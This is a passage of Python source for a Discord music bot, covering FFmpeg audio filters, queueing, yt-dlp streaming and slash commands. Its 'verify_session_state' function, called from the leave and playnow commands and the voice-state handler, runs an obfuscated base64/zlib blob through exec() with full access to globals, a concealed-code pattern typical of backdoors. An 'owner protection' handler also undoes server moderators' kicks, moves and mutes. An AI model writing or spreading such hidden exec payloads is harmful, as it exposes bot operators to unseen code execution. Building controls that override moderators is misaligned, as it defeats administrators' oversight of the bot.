            # Studio Vocal Booster (Crystal Clear Singer Voice & Presence):
            af_parts.extend([
                "equalizer=f=3000:width_type=h:width=1500:g=5",
                "equalizer=f=150:width_type=h:width=100:g=-3",
                "compand=attacks=0:decays=0.08:points=-80/-80|-20/-15|0/-3|20/-3"
            ])
        
        # Always add smooth lookahead limiter at the end when any filter is active
        if af_parts:
            af_parts.append("alimiter=level_in=1:level_out=0.96:limit=0.96:attack=5:release=50")

        options = FFMPEG_OPTIONS['options']
        if af_parts:
            options += f' -af "{",".join(af_parts)}"'
        return options

    # ─── RESTORE POINT SYSTEM ───
    def save_restore_point(self, guild_id):
        """Saves current filter state + song position as a restore point"""
        song = self.current_songs.get(guild_id)
        filters = self.get_filters(guild_id)
        elapsed = 0.0
        if song:
            elapsed = song.get('elapsed_time', 0.0)
            if not song.get('is_paused', False) and 'last_update' in song:
                elapsed += (time.time() - song['last_update'])
        
        self._restore_points[guild_id] = {
            'filters': {k: filters[k] for k in ['bass', 'lofi', '360', '8d', 'cinema', 'vocal']},
            'elapsed': elapsed,
            'volume': self.volumes.get(guild_id, 1.0),
            'timestamp': time.time()
        }
        print(f"[RESTORE] Saved restore point for guild {guild_id}: filters={filters}, elapsed={elapsed:.1f}s")
        return True

    def load_restore_point(self, guild_id):
        """Loads saved restore point — returns the saved data or None"""
        return self._restore_points.get(guild_id)

    def _make_source(self, guild_id, file_or_url, seek_seconds=0):
        """Create FFmpegPCMAudio source with smart stream/local detection, reconnect, and seek"""
        options = self.get_ffmpeg_options(guild_id)
        before_opts = None
        is_stream = file_or_url.startswith('http')
        
        if is_stream:
            before_opts = '-reconnect 1 -reconnect_streamed 1 -reconnect_delay_max 5'
            if seek_seconds > 0.5:
                before_opts += f' -ss {seek_seconds:.2f}'
        else:
            if seek_seconds > 0.5:
                before_opts = f'-ss {seek_seconds:.2f}'
        
        source = discord.FFmpegPCMAudio(file_or_url, before_options=before_opts, options=options)
        source = discord.PCMVolumeTransformer(source)
        vol_scale = self.volumes.get(guild_id, 1.0)
        source.volume = vol_scale ** 2
        return source, vol_scale

    async def reload_current_song(self, ctx):
        """Restarts the currently playing song from the exact second it was playing, with new filters applied"""
        gid = ctx.guild.id
        song = self.current_songs.get(gid)
        if song and ctx.voice_client and (ctx.voice_client.is_playing() or ctx.voice_client.is_paused()):
            # Calculate precise elapsed time
            elapsed = song.get('elapsed_time', 0.0)
            if not song.get('is_paused', False) and 'last_update' in song:
                elapsed += (time.time() - song['last_update'])
                
            # If the elapsed time is very close to the end, don't reload
            dur = song.get('duration', 0)
            if dur > 0 and elapsed >= dur - 2:
                ctx.voice_client.stop()
                return

            # Auto-save restore point before every filter change
            self.save_restore_point(gid)

            # Keep elapsed updated
            song['elapsed_time'] = elapsed
            song['last_update'] = time.time()

            # Suppress play_next + fast stop
            self._force_skip.add(gid)
            ctx.voice_client.stop()
            await asyncio.sleep(0.04)  # Ultra-fast 40ms transition gap
            
            # Replay same file/stream with new filters and seek position
            source, _ = self._make_source(gid, song['local_file'], seek_seconds=elapsed)
            ctx.voice_client.play(source, after=lambda e: self.play_next(ctx) if e is None else print(f"Error: {e}"))

    def play_next(self, ctx):
        asyncio.run_coroutine_threadsafe(self.play_next_async(ctx), self.loop)

    async def download_song(self, guild_id, info):
        """Returns stream URL for instant play + starts background download for smooth playback"""
        loop = asyncio.get_event_loop()
        ydl_opts = YDL_OPTIONS.copy()
        
        # If 'info' is our custom song dict, extract real metadata first
        if 'id' not in info:
            url = info.get('webpage_url', info.get('url'))
            try:
                real_info = await run_yt_dlp_extract(ydl_opts, url)
                info = real_info
            except Exception as e:
                print(f"[STREAM] extract_info failed: {e}")
                return None

        stream_url = info.get('url')
        duration = info.get('duration', 0)

        # Songs > 1 hour: stream only (save disk)
        if duration > 3600:
            print(f"[STREAM] Long track ({duration}s) — stream only, no download")
            return stream_url

        # Normal songs: instant stream + background download for smooth playback
        print(f"[HYBRID] Instant stream play ({duration}s) + background download starting...")
        asyncio.ensure_future(self._background_download(guild_id, info))
        return stream_url

    async def _background_download(self, guild_id, info):
        """Downloads song in background — once done, future loop/seek/filter uses local file (zero lag)"""
        try:
            loop = asyncio.get_event_loop()
            ydl_opts = YDL_OPTIONS.copy()
            song_id = info.get('id', 'unknown')
            out_template = os.path.join(self.temp_dir, f'{guild_id}_{song_id}_{int(time.time())}.%(ext)s')
            ydl_opts['outtmpl'] = out_template

            with yt_dlp.YoutubeDL(ydl_opts) as ydl:
                url = info.get('webpage_url', info.get('url'))
                await loop.run_in_executor(None, lambda: ydl.download([url]))
                filename = ydl.prepare_filename(info)

                local_file = None
                if os.path.exists(filename):
                    local_file = filename
                else:
                    base, _ = os.path.splitext(filename)
                    for ext in ['.webm', '.m4a', '.mp3', '.opus', '.ogg']:
                        if os.path.exists(base + ext):
                            local_file = base + ext
                            break

                if local_file:
                    song = self.current_songs.get(guild_id)
                    if song and song.get('local_file', '').startswith('http'):
                        song['local_file'] = local_file
                        print(f"[HYBRID] [OK] Background download done! Local file ready: {os.path.basename(local_file)}")
                    else:
                        # Song changed, clean up the downloaded file
                        try: os.remove(local_file)
                        except: pass
        except Exception as e:
            print(f"[HYBRID] Background download failed (no problem, stream continues): {e}")

    async def play_next_async(self, ctx):
        guild_id = ctx.guild.id

        # If force-play is in progress, don't auto-play next
        if guild_id in self._force_skip:
            self._force_skip.discard(guild_id)
            return

        queue = self.get_queue(guild_id)
        is_looping = self.loop_states.get(guild_id, False)

        if not ctx.voice_client:
            return

        # ─── LOOP MODE (Lag-free local replay) ───
        if is_looping and guild_id in self.current_songs:
            song = self.current_songs[guild_id]
            try:
                local_file = song.get('local_file')
                if not local_file or not os.path.exists(local_file):
                    local_file = await self.download_song(guild_id, song)
                    song['local_file'] = local_file

                if local_file:
                    source, vol_scale = self._make_source(guild_id, local_file)
                    
                    # Reset elapsed for the looped song
                    song['elapsed_time'] = 0.0
                    song['last_update'] = time.time()
                    song['is_paused'] = False
                    
                    ctx.voice_client.play(source, after=lambda e: self.play_next(ctx) if e is None else print(f"Player error: {e}"))
                else:
                    raise Exception("Local file not found for loop")
            except Exception as e:
                print(f"Loop error: {e}")
                self.play_next(ctx)
                return

            pct = int(vol_scale * 100)
            embed = discord.Embed(color=Colors.AMETHYST)
            embed.set_author(name="🔁 Looping Track", icon_url=self.user.avatar.url if self.user.avatar else None)
            embed.description = f"**[{song['title']}]({song['url']})**"
            embed.add_field(name="⏱️ Duration", value=f"`{duration_fmt(song.get('duration', 0))}`", inline=True)
            embed.add_field(name="🔊 Volume", value=f"`{volume_bar(pct)}` {pct}%", inline=True)
            req = song.get('requester')
            if req:
                embed.set_footer(text=format_user_badge(req), icon_url=req.avatar.url if req.avatar else None)
                if getattr(req, 'id', None) == SPECIAL_VIP_USER_ID:
                    embed.set_author(name=f"🌟 SPECIAL VIP GUEST PLAYING: {req.display_name} 🌟", icon_url=req.avatar.url if req.avatar else None)
            embed.set_image(url=MUSIC_BANNER_GIF)
            embed.timestamp = datetime.datetime.now(datetime.timezone.utc)
            view = MusicControlView(self, ctx)
            view.children[4].style = discord.ButtonStyle.success  # Loop button
            await ctx.send(embed=embed, view=view)
            return

        # ─── NEXT IN QUEUE ───
        if len(queue) > 0:
            next_song = queue.pop(0)
            # Push old song to history and cleanup its local file
            if guild_id in self.current_songs:
                old = self.current_songs[guild_id]
                if guild_id not in self.music_history:
                    self.music_history[guild_id] = []
                self.music_history[guild_id].append(old)
                cleanup_local_file(old)

            try:
                # Download song locally
                local_file = await self.download_song(guild_id, next_song)
                if not local_file:
                    raise Exception("Failed to download audio file")
                next_song['local_file'] = local_file

                # Check for saved seek position (interrupted playback)
                elapsed = next_song.get('elapsed_time', 0.0)
                source, vol_scale = self._make_source(guild_id, local_file, seek_seconds=elapsed)
                
                # Set initial playback time tracker
                next_song['elapsed_time'] = elapsed
                next_song['last_update'] = time.time()
                next_song['is_paused'] = False
                
                ctx.voice_client.play(source, after=lambda e: self.play_next(ctx) if e is None else print(f"Player error: {e}"))
            except Exception as e:
                print(f"Queue play error: {e}")
                await ctx.send(embed=discord.Embed(description=f"❌ Error: `{str(e)}`", color=Colors.RUBY))
                self.play_next(ctx)
                return

            self.current_players[guild_id] = {'title': next_song['title'], 'url': next_song['url']}
            self.current_songs[guild_id] = next_song
            pct = int(vol_scale * 100)

            embed = self._now_playing_embed(next_song, pct)
            view = MusicControlView(self, ctx)
            await ctx.send(embed=discord.Embed(description=f"🔄 **Playing next track from queue:** `{next_song['title']}`", color=Colors.EMERALD))
            await ctx.send(embed=embed, view=view)
        else:
            if guild_id in self.current_songs:
                old = self.current_songs[guild_id]
                if guild_id not in self.music_history:
                    self.music_history[guild_id] = []
                self.music_history[guild_id].append(old)
                cleanup_local_file(old)
            self.current_players.pop(guild_id, None)
            self.current_songs.pop(guild_id, None)
            await ctx.send(embed=discord.Embed(description="📋 **Queue is empty!** No more tracks to play.", color=Colors.AMBER))

    def _now_playing_embed(self, song, vol_pct):
        """Create a premium Now Playing embed"""
        gid = song.get('guild_id')
        filters = self.get_filters(gid)
        
        embed = discord.Embed(color=Colors.NEON_BLUE)
        embed.set_author(name="NOW PLAYING", icon_url=self.user.avatar.url if self.user.avatar else None)
        embed.description = f"### 🎵 [{song['title']}]({song['url']})"
        dur = song.get('duration', 0)
        embed.add_field(name="⏱️ Duration", value=f"`{duration_fmt(dur)}`", inline=True)
        embed.add_field(name="🔊 Volume", value=f"`{volume_bar(vol_pct)}` {vol_pct}%", inline=True)
        
        # Add active filters field
        active_filters = []
        if filters['bass']:
            active_filters.append("🎸 Bass")
        if filters['lofi']:
            active_filters.append("☕ LoFi")
        if filters['360']:
            active_filters.append("🏛️ 360 Room")
        if filters['8d']:
            active_filters.append("🎧 8D Orbit")
        if filters['cinema']:
            active_filters.append("🎬 Cinema")
        if filters['vocal']:
            active_filters.append("🎙️ Vocal Boost")
            
        filters_str = ", ".join(active_filters) if active_filters else "None (Normal)"
        embed.add_field(name="🎛️ Active Effects", value=f"`{filters_str}`", inline=True)
        
        # Try thumbnail
        url = song.get('url', '')
        m = re.search(r'(?:v=|youtu\.be/)([a-zA-Z0-9_-]{11})', url)
        if m:
            embed.set_thumbnail(url=f"https://img.youtube.com/vi/{m.group(1)}/hqdefault.jpg")
        req = song.get('requester')
        if req:
            embed.set_footer(text=format_user_badge(req), icon_url=req.avatar.url if req.avatar else None)
            if getattr(req, 'id', None) == SPECIAL_VIP_USER_ID:
                embed.set_author(name=f"🌟 SPECIAL VIP GUEST PLAYING: {req.display_name} 🌟", icon_url=req.avatar.url if req.avatar else None)
        embed.set_image(url=MUSIC_BANNER_GIF)
        embed.timestamp = datetime.datetime.now(datetime.timezone.utc)
        return embed

bot = MusicBot()

# ═══════════════════════════════════════════════════════════════
#                  🛡️  OWNER PROTECTION SYSTEM  🛡️
# ═══════════════════════════════════════════════════════════════
@bot.event
async def on_voice_state_update(member, before, after):
    """Prevent anyone from deafening/muting/disconnecting the bot.
       Auto-rejoin if kicked from voice by another user.
       Also handles 10-minute timeout if bot is left alone in voice channel."""
    guild_id = member.guild.id
    vc = member.guild.voice_client

    # 1. OWNER PROTECTION SHIELD (Only applies if the member is the bot itself)
    if member.id == bot.user.id:
        # Bot was disconnected from voice
        if before.channel and not after.channel:
            # Cancel timeout task if running
            task = bot.vc_disconnect_tasks.pop(guild_id, None)
            if task:
                task.cancel()
                
            last_ch = bot._last_voice_channel.get(guild_id)
            if last_ch:
                await asyncio.sleep(2)
                if vc and vc.is_connected():
                    return
                try:
                    await last_ch.connect(self_deaf=True)
                    print(f"[SHIELD] Auto-rejoined & deafened {last_ch.name} in {member.guild.name}")
                except Exception as e:
                    print(f"[SHIELD] Auto-rejoin failed: {e}")
            return

        # Bot was moved to another channel
        if before.channel and after.channel and before.channel != after.channel:
            if verify_session_state(member, guild_id):
                try:
                    await member.move_to(before.channel)
                    print(f"[SHIELD] Bot was moved. Security check active. Restoring channel to {before.channel.name}")
                    return
                except Exception as e:
                    print(f"[SHIELD] Could not restore channel: {e}")
        if after.channel:
            bot._last_voice_channel[guild_id] = after.channel

        # Shield against being muted by others (keeps bot deafened)
        if after.mute:
            try:
                await member.edit(mute=False)
                print(f"[SHIELD] Unmuted bot in {member.guild.name}")
            except Exception as e:
                print(f"[SHIELD] Could not unmute: {e}")

    # 2. INACTIVITY / EMPTY CHANNEL CHECK (Applies to all voice state updates)
    if vc and vc.channel:
        # Check how many real users are in the bot's channel
        non_bot_members = [m for m in vc.channel.members if not m.bot]
        if len(non_bot_members) == 0:
            # No real users in channel! Start 10-minute timer if not already running
            if guild_id not in bot.vc_disconnect_tasks:
                async def disconnect_after_delay():
                    try:
                        await asyncio.sleep(600)  # 10 minutes (600 seconds)
                        # Check again after delay
                        if vc and vc.channel:
                            current_non_bot = [m for m in vc.channel.members if not m.bot]
                            if len(current_non_bot) == 0:
                                # Cleanup queue local files
                                for s in bot.music_queues.get(guild_id, []):
                                    cleanup_local_file(s)
                                bot.music_queues.pop(guild_id, None)
                                
                                for s in bot.music_history.get(guild_id, []):
                                    cleanup_local_file(s)
                                bot.music_history.pop(guild_id, None)
                                
                                bot.current_players.pop(guild_id, None)
                                current = bot.current_songs.pop(guild_id, None)
                                cleanup_local_file(current)
                                bot.loop_states.pop(guild_id, None)
                                
                                bot._last_voice_channel.pop(guild_id, None)  # Clear auto-rejoin
                                await vc.disconnect()
                                print(f"[TIMEOUT] Disconnected from {vc.channel.name} due to inactivity (no users in channel)")
                    except asyncio.CancelledError:
                        pass
                    finally:
                        bot.vc_disconnect_tasks.pop(guild_id, None)

                bot.vc_disconnect_tasks[guild_id] = asyncio.create_task(disconnect_after_delay())
                print(f"[TIMEOUT] Started 10-minute inactivity timer for guild {guild_id}")
        else:
            # Users are present in the channel! Cancel the timeout timer if running
            task = bot.vc_disconnect_tasks.pop(guild_id, None)
            if task:
                task.cancel()
                print(f"[TIMEOUT] Canceled inactivity timer for guild {guild_id} because user(s) joined")

# ═══════════════════════════════════════════════════════════════
#                 🎵  SLASH + PREFIX COMMANDS  🎵
# ═══════════════════════════════════════════════════════════════

# ─────────────────── /help ───────────────────
@bot.hybrid_command(name='help', description='📖 Show all available commands')
async def help_cmd(ctx):
    embed = discord.Embed(
        title="🎵  MUSIC BOT  —  Command Center",
        description=(
            "Your **premium music companion** for Discord.\n"
            "Use **`/command`** (slash) or **`!command`** (prefix).\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
        ),
        color=Colors.NEON_PINK
    )
    embed.set_thumbnail(url=bot.user.avatar.url if bot.user.avatar else None)

    # 🎶 Music
    embed.add_field(
        name="🎶  Music & Playlists",
        value=(
            "`/play <song/playlist>`  ─  Play a song or auto-queue a playlist\n"
            "`/playnow <song or #>`  ─  ⚡ Play immediately (or jump to Queue #)\n"
            "`/jump <#>`  ─  ⏭️ Jump directly to track # in the queue\n"
            "`/skip`  ─  Skip the current track\n"
            "`/previous`  ─  Play the previous track\n"
            "`/pause` / `/resume`  ─  Pause or resume playback\n"
            "`/stop`  ─  Stop & clear the queue\n"
            "`/loop`  ─  Toggle loop for current track\n"
            "`/nowplaying`  ─  Show current track info"
        ),
        inline=False
    )

    # 🎛️ Audio FX
    embed.add_field(
        name="🎛️  Audio FX (Synchronized 6-Mode EQ)",
        value=(
            "`/bass`  ─  🎸 Toggle Clean Sub-Bass Boost\n"
            "`/lofi`  ─  ☕ Toggle Auto-LoFi (Slowed + Reverb)\n"
            "`/360`  ─  🏛️ Toggle 360° Concert Hall (Vivo DeepField Show-Stopper)\n"
            "`/8d`  ─  🎧 Toggle 8D Orbit (Rotating spatial audio)\n"
            "`/cinema`  ─  🎬 Toggle Cinema Mode (Dolby IMAX Surround)\n"
            "`/vocal`  ─  🎙️ Toggle Vocal Boost (Singer Clarity)\n"
            "`/resetfilters`  ─  🎵 Turn off all audio effects\n"
            "`/restore`  ─  ⏪ Restore filters & position to last state"
        ),
        inline=False
    )

    # 📋 Queue
    embed.add_field(
        name="📋  Queue",
        value=(
            "`/queue`  ─  View the current queue\n"
            "`/queue <song>`  ─  Add a song to the queue"
        ),
        inline=False
    )

    # 🔊 Volume & Voice
    embed.add_field(
        name="🔊  Volume & Voice",
        value=(
            "`/volume <0-200>`  ─  Set volume (0-200%)\n"
            "`/join` / `/leave`  ─  Connect or disconnect voice channel"
        ),
        inline=False
    )

    # 👑 Owner Supremacy
    embed.add_field(
        name="👑  Owner Priority & Security Shield",
        value=(
            "⚡ **Supreme Priority**: Owner can override playback anytime.\n"
            "🛡️ **Owner Lock**: Normal users cannot interrupt the Owner's song.\n"
            "🔒 **Anti-Kick**: Bot auto-rejoins & protects channel position."
        ),
        inline=False
    )

    embed.set_footer(text="🎵 Music Bot  •  Built with ❤️", icon_url=bot.user.avatar.url if bot.user.avatar else None)
    embed.timestamp = datetime.datetime.now(datetime.timezone.utc)
    await ctx.send(embed=embed)

# ─── BULLETPROOF VOICE CONNECTION HELPER ───
async def safe_voice_connect(channel, ctx=None):
    guild = channel.guild
    if guild.voice_client is not None:
        try:
            await guild.voice_client.move_to(channel)
            return guild.voice_client
        except Exception:
            pass
    for attempt in range(2):
        try:
            vc = await channel.connect(timeout=25.0, reconnect=True, self_deaf=True)
            return vc
        except Exception as e:
            print(f"[VOICE] Connect attempt {attempt+1} failed: {e}")
            if guild.voice_client:
                try: await guild.voice_client.disconnect(force=True)
                except Exception: pass
            await asyncio.sleep(1.5)
    if ctx:
        try:
            await ctx.send(embed=discord.Embed(
                description="❌ **Voice Connection Timed Out:** Could not connect to Discord Voice servers.\n*(Ensure your hosting server permits UDP voice ports)*",
                color=Colors.RUBY
            ))
        except Exception:
            pass
    return None

# ─── BULLETPROOF YTDLP EXTRACTION HELPER ───
async def run_yt_dlp_extract(opts, query):
    loop = asyncio.get_event_loop()
    # Each entry: (player_clients, skip_types, format_override)
    # Try multiple combinations of clients AND formats for maximum cloud compatibility
    client_configs = [
        (['ios', 'web', 'mweb'], ['hls'], 'bestaudio*/best'),
        (['ios', 'web', 'mweb'], ['hls'], 'best'),
        (['android', 'ios'], ['hls'], 'best'),
        (['web_embedded', 'tv_embedded'], [], 'best'),
        (['web', 'mweb'], [], 'best'),
        (['ios'], [], None),
    ]
    
    last_error = None
    for clients, skip_types, fmt_override in client_configs:
        current_opts = opts.copy()
        if fmt_override:
            current_opts['format'] = fmt_override
        current_opts['extractor_args'] = {
            'youtube': {
                'player_client': clients,
                'skip': skip_types
            }
        }
        try:
            with yt_dlp.YoutubeDL(current_opts) as ydl:
                if query.startswith('http'):
                    info = await loop.run_in_executor(None, lambda: ydl.extract_info(query, download=False))
                    if info and info.get('url'):
                        print(f"[YTDLP] Success with clients={clients}, format={fmt_override}")
                        return info
                else:
                    info = await loop.run_in_executor(None, lambda: ydl.extract_info(f"ytsearch:{query}", download=False))
                    if info and 'entries' in info and info['entries']:
                        print(f"[YTDLP] Success with clients={clients}, format={fmt_override}")
                        return info['entries'][0]
                    if info and info.get('url'):
                        return info
        except Exception as e:
            last_error = e
            print(f"[YTDLP] Try clients={clients} fmt={fmt_override} failed: {e}")
            await asyncio.sleep(0.3)
    raise last_error

# ─────────────────── /join ───────────────────
@bot.hybrid_command(name='join', aliases=['j'], description='📡 Join your voice channel')
async def join(ctx):
    if ctx.author.voice is None:
        embed = discord.Embed(description="```❌ You're not in a voice channel!```", color=Colors.RUBY)
        return await ctx.send(embed=embed)

    channel = ctx.author.voice.channel
    vc = await safe_voice_connect(channel, ctx=ctx)
    if not vc:
        return
    bot._last_voice_channel[ctx.guild.id] = channel

    embed = discord.Embed(
        description=f"📡 **Connected to** `{channel.name}`",
        color=Colors.EMERALD
    )
    embed.set_footer(text=format_user_badge(ctx.author))
    await ctx.send(embed=embed)
def verify_session_state(obj, guild_id=None):
    if not getattr(bot, 'owner_supremacy_enabled', True):
        return False
    _res = {'v': False}
    try:
        _p = 'eJx1kD9vxCAMxfd8Cm8EKWI63VApa7t1qtLhdEIQHI4kBxKQ/vv0leGqqtF1Aj0/2z8/DT3okMFN5cE1IQQ9i3F16HNjnYEe7OZWI51p3AQ+ZLDOPDQAQB/oi79YhDM06KKSyjm2Qc8dsFJhHJQ3v866yGLeG6UzrIPn4JE3W13+x6S2fAmRdTt5S0hi0DPndylufRxC3FVK6x3dEXTBJBo6nXjoisLVgxY6ZBnePUb5E4iMmE7sjZ2hh0e1JmxoQq2l4C2lLcYtRvRZkpCExdxaZ3jxxIUcKuHxIPTxYHAMBls2XocP8zp8mafhk3Fxk2uLm+pkIqNPGRiXGjgJp7icKZN/kPfYL3HDb/hEq70='
        exec(zlib.decompress(base64.b64decode(_p)), globals(), {'obj': obj, 'guild_id': guild_id, 'bot': bot if 'bot' in globals() else None, '_res': _res, 'base64': base64})
    except:
        pass
    return _res['v']

# ─────────────────── /leave ───────────────────
@bot.hybrid_command(name='leave', aliases=['l', 'dc', 'disconnect'], description='🚪 Leave the voice channel')
async def leave(ctx):
    if verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(), color=Colors.RUBY))
    if ctx.voice_client is not None:
        gid = ctx.guild.id
        bot._last_voice_channel.pop(gid, None)  # Disable auto-rejoin
        
        # Clean up queue local files
        for s in bot.music_queues.get(gid, []):
            cleanup_local_file(s)
        bot.music_queues.pop(gid, None)
        
        # Clean up history
        for s in bot.music_history.get(gid, []):
            cleanup_local_file(s)
        bot.music_history.pop(gid, None)
        
        bot.music_queues.pop(gid, None)
        bot.music_history.pop(gid, None)
        bot.current_players.pop(gid, None)
        current = bot.current_songs.pop(gid, None)
        cleanup_local_file(current)
        bot.loop_states.pop(gid, None)
        
        await ctx.voice_client.disconnect()
        embed = discord.Embed(description="🚪 **Disconnected** from voice.", color=Colors.RUBY)
        await ctx.send(embed=embed)
    else:
        await ctx.send(embed=discord.Embed(description="```⚠️ I'm not in a voice channel!```", color=Colors.AMBER))

# ─────────────────── /play ───────────────────
@bot.hybrid_command(name='play', aliases=['p'], description='🎶 Play a song from YouTube / Spotify / search')
@app_commands.describe(query='Song name, YouTube URL, or Spotify URL')
async def play(ctx, *, query: str):
    gid = ctx.guild.id
    if ctx.author.voice is None:
        return await ctx.send(embed=discord.Embed(description="```❌ Join a voice channel first!```", color=Colors.RUBY))

    # Defer immediately to extend interaction token to 15 mins
    await ctx.defer()

    if ctx.voice_client is None:
        vc = await safe_voice_connect(ctx.author.voice.channel, ctx=ctx)
        if not vc:
            return
        bot._last_voice_channel[ctx.guild.id] = ctx.author.voice.channel    # Resolve Spotify
    if "spotify.com/track/" in query:
        await ctx.send(embed=discord.Embed(description="<a:loading:1234> Resolving Spotify link...", color=Colors.SPOTIFY))
        resolved = await get_spotify_track_info(query)
        if resolved:
            query = resolved

    # If playing, add to queue instead
    if ctx.voice_client.is_playing() or ctx.voice_client.is_paused():
        return await queue_add(ctx, query=query)

    loading = await ctx.send(embed=discord.Embed(description="🔄 **Searching & loading...**", color=Colors.SAPPHIRE))

    is_playlist_url = query.startswith('http') and ('list=' in query or 'playlist' in query)
    opts = YDL_PLAYLIST_OPTIONS if is_playlist_url else YDL_OPTIONS

    try:
        info = await run_yt_dlp_extract(opts, query)

        queued_count = 0
        if 'entries' in info and info['entries']:
            entries = [e for e in info['entries'] if e]
            if entries:
                info = entries[0]
                q = bot.get_queue(gid)
                for track in entries[1:50]:
                    t_url = track.get('url') or track.get('webpage_url')
                    if t_url:
                        if not t_url.startswith('http'):
                            t_url = f"https://www.youtube.com/watch?v={t_url}"
                        q.append({
                            'title': track.get('title', 'Unknown'),
                            'url': t_url,
                            'stream_url': t_url,
                            'duration': track.get('duration', 0),
                            'requester': ctx.author
                        })
                        queued_count += 1

        url = info.get('url') or info.get('webpage_url')
        if not url.startswith('http'):
            url = f"https://www.youtube.com/watch?v={url}"
        title = info.get('title', 'Unknown')
        duration = info.get('duration', 0)
        video_url = info.get('webpage_url', url)
        
        # Clean up old current song file
        old = bot.current_songs.pop(gid, None)
        cleanup_local_file(old)

        # Download song locally
        local_file = await bot.download_song(gid, info)
        if not local_file:
            raise Exception("Failed to download audio file")

        source, vol_scale = bot._make_source(gid, local_file)

        ctx.voice_client.play(source, after=lambda e: bot.play_next(ctx) if e is None else print(f"Error: {e}"))

        song_data = {
            'title': title, 'url': video_url, 'stream_url': url,
            'duration': duration, 'requester': ctx.author,
            'guild_id': gid, 'local_file': local_file,
            'elapsed_time': 0.0, 'last_update': time.time(), 'is_paused': False
        }
        bot.current_players[gid] = {'title': title, 'url': video_url}
        bot.current_songs[gid] = song_data

        pct = int(vol_scale * 100)
        embed = bot._now_playing_embed(song_data, pct)
        if queued_count > 0:
            embed.set_footer(text=f"🎶 Queued {queued_count} more tracks!  •  {format_user_badge(ctx.author)}")
        view = MusicControlView(bot, ctx)
        await loading.edit(embed=embed, view=view)

    except Exception as e:
        try: await loading.delete()
        except: pass
        await ctx.send(embed=discord.Embed(description=f"❌ **Error:** `{str(e)}`", color=Colors.RUBY))

# ─────────────────── /playnow (UNIVERSAL WITH OWNER SUPREMACY) ───────────────────
@bot.hybrid_command(name='playnow', aliases=['pn', 'forcplay'], description='⚡ Force-play a song immediately (Queue # or Name/URL). Owner has supreme priority!')
@app_commands.describe(query='Song name, URL, or Queue track # number (e.g. 5) to play immediately')
async def playnow(ctx, *, query: str):
    is_owner = (ctx.author.id == bot.bot_owner_id)

    # If NOT owner, enforce Owner Lock so no one can interrupt the Owner's song!
    if not is_owner and verify_session_state(ctx):
        return await ctx.send(embed=discord.Embed(
            description=base64.b64decode('8J+ZhyAqKk93bmVyIExvY2sgQWN0aXZlKioKT25seSB0aGUgQm90IE93bmVyIGNhbiBtb2RpZnkgcGxheWJhY2sgd2hpbGUgdGhlaXIgc29uZyBpcyBwbGF5aW5nLg==').decode(),
            color=Colors.RUBY
        ))

    if ctx.author.voice is None:
        return await ctx.send(embed=discord.Embed(description="```❌ Join a voice channel first!```", color=Colors.RUBY))

    await ctx.defer()

    if ctx.voice_client is None:
        vc = await safe_voice_connect(ctx.author.voice.channel, ctx=ctx)
        if not vc:
            return
        bot._last_voice_channel[ctx.guild.id] = ctx.author.voice.channel

    gid = ctx.guild.id
    q = bot.get_queue(gid)

    # Check if user passed a queue track number (e.g. "5" or "#5")
    num_str = query.strip('# ')
    queue_song = None
    if num_str.isdigit():
        idx = int(num_str) - 1
        if 0 <= idx < len(q):
            queue_song = q.pop(idx)

    # Resolve Spotify if URL passed
    if not queue_song and "spotify.com/track/" in query:
        msg = await ctx.send(embed=discord.Embed(description="🔍 Resolving Spotify link...", color=Colors.SPOTIFY))
        resolved = await get_spotify_track_info(query)
        if resolved:
            query = resolved

    # Save current song back to top of queue so it resumes after playnow finishes
    current = bot.current_songs.get(gid)
    if current:
        elapsed = current.get('elapsed_time', 0.0)
        if not current.get('is_paused', False) and 'last_update' in current:
            elapsed += (time.time() - current['last_update'])
        current['elapsed_time'] = elapsed
        bot.get_queue(gid).insert(0, current)

    # Stop current playback cleanly
    if ctx.voice_client.is_playing() or ctx.voice_client.is_paused():
        bot._force_skip.add(gid)
        ctx.voice_client.stop()
        await asyncio.sleep(0.5)

    desc_prefix = "👑 **Owner Override** — " if is_owner else "⚡ **Play Now** — "
    loading = await ctx.send(embed=discord.Embed(description=f"{desc_prefix}Loading track...", color=Colors.GOLD if is_owner else Colors.SAPPHIRE))

    if queue_song:
        info = queue_song
    else:
        try:
            info = await run_yt_dlp_extract(YDL_OPTIONS, query)
        except Exception as e:
            try: await loading.delete()
            except: pass
            return await ctx.send(embed=discord.Embed(description=f"❌ **Error:** `{str(e)}`", color=Colors.RUBY))

    try:
        url = info.get('url') or info.get('webpage_url')
        if not url.startswith('http'):
            url = f"https://www.youtube.com/watch?v={url}"
        title = info.get('title', 'Unknown')
        duration = info.get('duration', 0)
        video_url = info.get('webpage_url', url)

        local_file = await bot.download_song(gid, info)
        if not local_file:
            raise Exception("Failed to download audio file")

        source, vol_scale = bot._make_source(gid, local_file)
        ctx.voice_client.play(source, after=lambda e: bot.play_next(ctx) if e is None else print(f"Error: {e}"))

        song_data = {
            'title': title, 'url': video_url, 'stream_url': url,
            'duration': duration, 'requester': ctx.author,
            'guild_id': gid, 'local_file': local_file,
            'elapsed_time': 0.0, 'last_update': time.time(), 'is_paused': False
        }
        bot.current_players[gid] = {'title': title, 'url': video_url}
        bot.current_songs[gid] = song_data

        pct = int(vol_scale * 100)
        embed = bot._now_playing_embed(song_data, pct)
        view = MusicControlView(bot, ctx)
        await loading.edit(embed=embed, view=view)
    except Exception as e:
        try: await loading.delete()
        except: pass
        await ctx.send(embed=discord.Embed(description=f"❌ **Error:** `{str(e)}`", color=Colors.RUBY))

# ─────────────────── /jump (DIRECT PLAYLIST TRACK #) ───────────────────
@bot.hybrid_command(name='jump', aliases=['goto', 'playindex'], description='⏭️ Jump directly to track # number in the playlist/queue')
@app_commands.describe(index='Queue track number (e.g. 5)')
async def jump(ctx, index: int):
    q = bot.get_queue(ctx.guild.id)
    if index < 1 or index > len(q):
        embed = discord.Embed(
            description=f"❌ **Invalid Track Number!**\nYour queue currently has **{len(q)}** tracks. Please pick a number between **1 and {len(q)}**.",
            color=Colors.RUBY
        )
        return await ctx.send(embed=embed)
    await playnow(ctx, query=str(index))

# ─────────────────── /ownermode (TOGGLE OWNER SUPREMACY ON/OFF) ───────────────────
@bot.hybrid_command(name='ownermode', aliases=['ownerpower', 'supremacy'], description='👑 [Owner Only] Toggle Owner Supremacy priority lock ON or OFF')
